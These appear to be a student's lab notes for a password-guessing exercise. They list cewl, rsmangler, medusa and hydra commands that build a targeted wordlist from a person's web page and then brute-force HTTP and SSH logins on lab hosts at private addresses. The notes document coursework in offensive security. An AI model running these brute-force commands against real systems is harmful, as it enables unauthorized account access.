# NOTES:

## Cewl Usage:
* Create a wordlist: `cewl -w devinList.txt -d 0 -url http://10.0.5.21/bios/devin/`

## Rsmangler Usage:
* `cat devinKey.txt | rsmangler -y -T -m 9 -x 12 -d -f -> devin_pass.txt`

## Medusa Usage:
* `medusa -h 10.0.5.20 -u dpaden -P devin_pass.txt -M http`

## Hydra Usage:
* `hydra -l devin.paden -P devin_pass.txt -f 10.0.5.20 ssh`

## Issues:
* I had an issue with rsmangler where the `-T` parameter for LEET speak would not work. I instead used the `-t` parameter and the command worked.

## Reflection:
Link to my Reflection: [Lab 5.1 Reflection](https://github.com/jacktbroph/Tech-Journal/wiki/Lab-5.1:-Password-Guessing-Reflection)
